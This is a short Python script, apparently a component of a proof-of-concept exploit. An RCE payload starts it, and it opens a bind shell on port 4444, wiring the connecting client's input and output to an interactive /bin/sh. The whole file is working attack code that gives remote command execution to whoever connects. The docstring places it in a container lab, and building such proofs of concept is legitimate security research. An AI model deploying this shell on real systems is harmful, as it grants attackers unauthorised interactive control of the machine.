#!/usr/bin/env python3
"""Bind shell started by the RCE payload (system("python3 /opt/poc/shell.py")).

Listens on 0.0.0.0:4444 inside the container; run.sh publishes it on the
host's loopback.  One connection: stdio is wired to /bin/sh -i.
"""
import os
import socket
import subprocess
import traceback

HOST = "0.0.0.0"
PORT = 4444
LOG = "/tmp/shell.log"


def log(msg):
    try:
        with open(LOG, "a") as f:
            f.write("%d: %s\n" % (os.getpid(), msg))
    except Exception:
        pass


log("start ppid=%d" % os.getppid())
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HOST, PORT))
s.listen(1)
log("listening fd=%d" % s.fileno())
c, peer = s.accept()
log("accepted fd=%d peer=%r" % (c.fileno(), peer))
for fd in (0, 1, 2):
    os.dup2(c.fileno(), fd)
log("dup2 done; tty0=%r tty1=%r" % (os.isatty(0), os.isatty(1)))
try:
    rc = subprocess.call(["/bin/sh", "-i"])
    log("sh rc=%r" % rc)
except BaseException as exc:
    log("sh exception %r" % exc)
    log(traceback.format_exc())
